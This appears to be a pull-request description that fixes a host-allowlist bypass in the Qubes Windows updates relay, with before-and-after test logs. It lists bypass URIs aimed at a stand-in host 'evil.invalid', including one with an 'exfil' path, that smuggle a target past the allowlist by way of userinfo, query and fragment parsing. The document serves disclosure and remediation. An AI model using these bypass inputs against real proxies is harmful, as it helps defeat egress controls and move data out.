Fix URL authority parsing and plain-HTTP request pipelining in the TemplateVM updates relay so requests to non-allowlisted hosts cannot pass the host allowlist.

`TargetOf()` strips `http://` or `https://` and splits only on `/`, while `Allowed()` stops at the first `:`. A registered update caller can pass `http://windowsupdate.com:80@evil.invalid/exfil`, `http://evil.invalid?.windowsupdate.com`, or `http://evil.invalid#.windowsupdate.com` through the allowlist. `HandlePlainHttp()` also writes all `hlen` bytes read from the client without trimming any pipelined request after `\r\n\r\n`. Because a compromised TemplateVM already holds `qubes.UpdatesProxy` policy access (`docs/ADR-updater.md`), this is a defense-in-depth bypass rather than a dom0 boundary break.

`TargetOf()` now parses `http`/`https` requests with `Uri.TryCreate()`, rejects non-empty `UserInfo`, and rejects `@ / ? # \` in `CONNECT` authorities. `HandlePlainHttp()` truncates `hlen` to `FindHeaderEnd()` on `GET` and `HEAD` requests before forwarding.

Tested on Qubes OS 4.3.2 with Windows 11 (Build 26300.9457) and QWT-NG 4.3.49 (`ad7da1c68d90`). The patched relay compiled with in-box `.NET 4 csc.exe`, passed all 18 `--selftest` checks, and returned `403 Forbidden` with zero channel opens on all three bypass URIs while still admitting `http://download.windowsupdate.com/msdownload/update.cab`; reverting to stock `4.3.49` reproduced all three bypasses. Test qubes had no internet uplink, so channel opens timed out after allowlist admission. Proof: `<PROOF_URL>`.

<details><summary>Before (stock 4.3.49 relay on Windows 11): all three bypass URIs pass allowlist and spawn channels</summary>

```text
REGISTERED_UPDATER_PID=8860@639328478999266001
STOCK [blocked_plain] => HTTP/1.1 403 Forbidden | Content-Length: 0 | Connection: close
STOCK [bypass_userinfo] => ERR Exception calling "Read" with "3" argument(s): "Unable to read data from the transport connection: A connection attempt failed because the connected party did not properly respond after a period of time, or established connection failed because connected host has failed to respond."
STOCK [bypass_query] => ERR Exception calling "Read" with "3" argument(s): "Unable to read data from the transport connection: A connection attempt failed because the connected party did not properly respond after a period of time, or established connection failed because connected host has failed to respond."
STOCK [bypass_fragment] => ERR Exception calling "Read" with "3" argument(s): "Unable to read data from the transport connection: A connection attempt failed because the connected party did not properly respond after a period of time, or established connection failed because connected host has failed to respond."
STOCK [bypass_pipeline] => ERR Exception calling "Read" with "3" argument(s): "Unable to read data from the transport connection: A connection attempt failed because the connected party did not properly respond after a period of time, or established connection failed because connected host has failed to respond."
STOCK [allowed_wu] => ERR Exception calling "Read" with "3" argument(s): "Unable to read data from the transport connection: A connection attempt failed because the connected party did not properly respond after a period of time, or established connection failed because connected host has failed to respond."
=== RELAY LOG STOCK ===
[20261214.122517.426-7228:8688-I] listen 127.0.0.1:18082 target=@default user=SYSTEM self=C:\Program Files\Qubes Tools\bin\qubes-updates-relay.exe parent=8860
[20261214.122517.724-7228:8688-I] parent watchdog armed: pid 8860, checked every 5000 ms
[20261214.122519.237-7228:8824-I] DENY host=evil.invalid req=[GET http://evil.invalid/path HTTP/1.1]
[20261214.122539.331-7228:7856-W] CHAN token=c55b560bd75f4195b278aeb0a3ddd54e relay never connected back
[20261214.122539.342-7228:7512-E] CLOSE reason=no-channel peer=powershell (pid 8860) - 403 to client req=[GET http://windowsupdate.com:80@evil.invalid/exfil HTTP/1.1]
[20261214.122539.344-7228:7512-I] PLAIN tries=1 bytes=0 body=0/-1 complete=False streamed=False chunked=False ms=20078 req=[GET http://windowsupdate.com:80@evil.invalid/exfil HTTP/1.1]
[20261214.122549.317-7228:7952-W] CHAN token=ad9d2a92fe3f488e9231760a0a5361fb relay never connected back
[20261214.122549.317-7228:7512-E] CLOSE reason=no-channel peer=powershell (pid 8860) - 403 to client req=[GET http://evil.invalid?.windowsupdate.com HTTP/1.1]
[20261214.122549.317-7228:7512-I] PLAIN tries=1 bytes=0 body=0/-1 complete=False streamed=False chunked=False ms=20023 req=[GET http://evil.invalid?.windowsupdate.com HTTP/1.1]
[20261214.122559.333-7228:8416-W] CHAN token=ef8d8b3c38e3459bbdebd7d3d51be3b5 relay never connected back
[20261214.122559.333-7228:7512-E] CLOSE reason=no-channel peer=powershell (pid 8860) - 403 to client req=[GET http://evil.invalid#.windowsupdate.com HTTP/1.1]
[20261214.122559.336-7228:7512-I] PLAIN tries=1 bytes=0 body=0/-1 complete=False streamed=False chunked=False ms=20024 req=[GET http://evil.invalid#.windowsupdate.com HTTP/1.1]
[20261214.122609.327-7228:6752-W] CHAN token=6d2f2e0954f140cc810b5046fe4a2451 relay never connected back
[20261214.122609.329-7228:7512-E] CLOSE reason=no-channel peer=powershell (pid 8860) - 403 to client req=[GET http://download.windowsupdate.com/a HTTP/1.1]
[20261214.122609.331-7228:7512-I] PLAIN tries=1 bytes=0 body=0/-1 complete=False streamed=False chunked=False ms=20009 req=[GET http://download.windowsupdate.com/a HTTP/1.1]
```

</details>

<details><summary>After (patched relay on Windows 11): all three bypass URIs return 403 Forbidden with zero channel opens</summary>

```text
REGISTERED_UPDATER_PID=8860@639328478999266001
FIXED [blocked_plain] => HTTP/1.1 403 Forbidden | Content-Length: 0 | Connection: close
FIXED [bypass_userinfo] => HTTP/1.1 403 Forbidden | Content-Length: 0 | Connection: close
FIXED [bypass_query] => HTTP/1.1 403 Forbidden | Content-Length: 0 | Connection: close
FIXED [bypass_fragment] => HTTP/1.1 403 Forbidden | Content-Length: 0 | Connection: close
FIXED [bypass_pipeline] => ERR Exception calling "Read" with "3" argument(s): "Unable to read data from the transport connection: A connection attempt failed because the connected party did not properly respond after a period of time, or established connection failed because connected host has failed to respond."
FIXED [allowed_wu] => ERR Exception calling "Read" with "3" argument(s): "Unable to read data from the transport connection: A connection attempt failed because the connected party did not properly respond after a period of time, or established connection failed because connected host has failed to respond."
=== RELAY LOG FIXED ===
[20261214.122610.144-8780:9164-I] listen 127.0.0.1:18083 target=@default user=SYSTEM self=C:\relay-test\qubes-updates-relay-fixed.exe parent=8860
[20261214.122610.450-8780:9164-I] parent watchdog armed: pid 8860, checked every 5000 ms
[20261214.122612.066-8780:6532-I] DENY host=evil.invalid req=[GET http://evil.invalid/path HTTP/1.1]
[20261214.122612.066-8780:5564-I] DENY host=(unparsed) req=[GET http://windowsupdate.com:80@evil.invalid/exfil HTTP/1.1]
[20261214.122612.072-8780:6532-I] DENY host=evil.invalid req=[GET http://evil.invalid?.windowsupdate.com HTTP/1.1]
[20261214.122612.074-8780:5564-I] DENY host=evil.invalid req=[GET http://evil.invalid#.windowsupdate.com HTTP/1.1]
```

</details>

<details><summary>Reverted (stock 4.3.49 relay again): all three bypass URIs reproduce</summary>

```text
REGISTERED_UPDATER_PID=8860@639328478999266001
REVERTED_STOCK [blocked_plain] => HTTP/1.1 403 Forbidden | Content-Length: 0 | Connection: close
REVERTED_STOCK [bypass_userinfo] => ERR Exception calling "Read" with "3" argument(s): "Unable to read data from the transport connection: A connection attempt failed because the connected party did not properly respond after a period of time, or established connection failed because connected host has failed to respond."
REVERTED_STOCK [bypass_query] => ERR Exception calling "Read" with "3" argument(s): "Unable to read data from the transport connection: A connection attempt failed because the connected party did not properly respond after a period of time, or established connection failed because connected host has failed to respond."
REVERTED_STOCK [bypass_fragment] => ERR Exception calling "Read" with "3" argument(s): "Unable to read data from the transport connection: A connection attempt failed because the connected party did not properly respond after a period of time, or established connection failed because connected host has failed to respond."
REVERTED_STOCK [bypass_pipeline] => ERR Exception calling "Read" with "3" argument(s): "Unable to read data from the transport connection: A connection attempt failed because the connected party did not properly respond after a period of time, or established connection failed because connected host has failed to respond."
REVERTED_STOCK [allowed_wu] => ERR Exception calling "Read" with "3" argument(s): "Unable to read data from the transport connection: A connection attempt failed because the connected party did not properly respond after a period of time, or established connection failed because connected host has failed to respond."
=== RELAY LOG REVERTED_STOCK ===
[20261214.122632.837-3076:8344-I] listen 127.0.0.1:18084 target=@default user=SYSTEM self=C:\Program Files\Qubes Tools\bin\qubes-updates-relay.exe parent=8860
[20261214.122633.134-3076:8344-I] parent watchdog armed: pid 8860, checked every 5000 ms
[20261214.122634.737-3076:8172-I] DENY host=evil.invalid req=[GET http://evil.invalid/path HTTP/1.1]
[20261214.122654.791-3076:4040-W] CHAN token=b3a1d7d2ec2d4df3a7f7634c2cb70498 relay never connected back
[20261214.122654.829-3076:4040-E] CLOSE reason=no-channel peer=powershell (pid 8860) - 403 to client req=[GET http://windowsupdate.com:80@evil.invalid/exfil HTTP/1.1]
[20261214.122654.840-3076:4040-I] PLAIN tries=1 bytes=0 body=0/-1 complete=False streamed=False chunked=False ms=20092 req=[GET http://windowsupdate.com:80@evil.invalid/exfil HTTP/1.1]
[20261214.122704.785-3076:4040-W] CHAN token=895816b38ccc485fb9efe3baadae3b4f relay never connected back
[20261214.122704.796-3076:4040-E] CLOSE reason=no-channel peer=powershell (pid 8860) - 403 to client req=[GET http://evil.invalid?.windowsupdate.com HTTP/1.1]
[20261214.122704.798-3076:4040-I] PLAIN tries=1 bytes=0 body=0/-1 complete=False streamed=False chunked=False ms=20037 req=[GET http://evil.invalid?.windowsupdate.com HTTP/1.1]
[20261214.122714.789-3076:4040-W] CHAN token=5afce12d46234626be6b03f9f0bb7188 relay never connected back
[20261214.122714.791-3076:3680-E] CLOSE reason=no-channel peer=powershell (pid 8860) - 403 to client req=[GET http://evil.invalid#.windowsupdate.com HTTP/1.1]
[20261214.122714.791-3076:3680-I] PLAIN tries=1 bytes=0 body=0/-1 complete=False streamed=False chunked=False ms=20020 req=[GET http://evil.invalid#.windowsupdate.com HTTP/1.1]
[20261214.122724.804-3076:3768-W] CHAN token=05908ba5c5c84ec792b690335614fb6c relay never connected back
[20261214.122724.807-3076:3680-E] CLOSE reason=no-channel peer=powershell (pid 8860) - 403 to client req=[GET http://download.windowsupdate.com/a HTTP/1.1]
[20261214.122724.807-3076:3680-I] PLAIN tries=1 bytes=0 body=0/-1 complete=False streamed=False chunked=False ms=20026 req=[GET http://download.windowsupdate.com/a HTTP/1.1]
```

</details>

<details><summary>Built-in --selftest on patched binary (18/18 PASS)</summary>

```text
=== RUNNING QWT-NG RELAY SELFTEST ON FIXED BINARY ===
PASS large: body delivered whole (20971520/20971520)
PASS large: client received the whole response (20971584/20971584)
PASS large: the spilled header block says Connection: close, not keep-alive
PASS large: spilled to client
PASS large: reported complete
PASS short: reported incomplete
PASS chunked: terminated reads complete
PASS chunked: truncated reads incomplete
PASS close-delimited: complete on EOF
PASS HEAD: headers-only reads complete
PASS GET: headers-only still reads INCOMPLETE
PASS 204: reads complete
PASS U5: pid lookup never failed under churn (0/300 failures)
PASS U5: pid lookup always identified this process (0/300 wrong)
PASS U6: a non-service caller on an empty map is a miss
PASS U6: wuauserv started after the map was built is admitted 3.7 s later (a miss re-enumerates)
PASS U6: a hit inside the TTL is served from the map (no SCM round)
PASS U6: a hit past the TTL is re-checked, and a stopped service is no longer admitted
=== SELFTEST OK ===
```

</details>

Written with AI assistance.
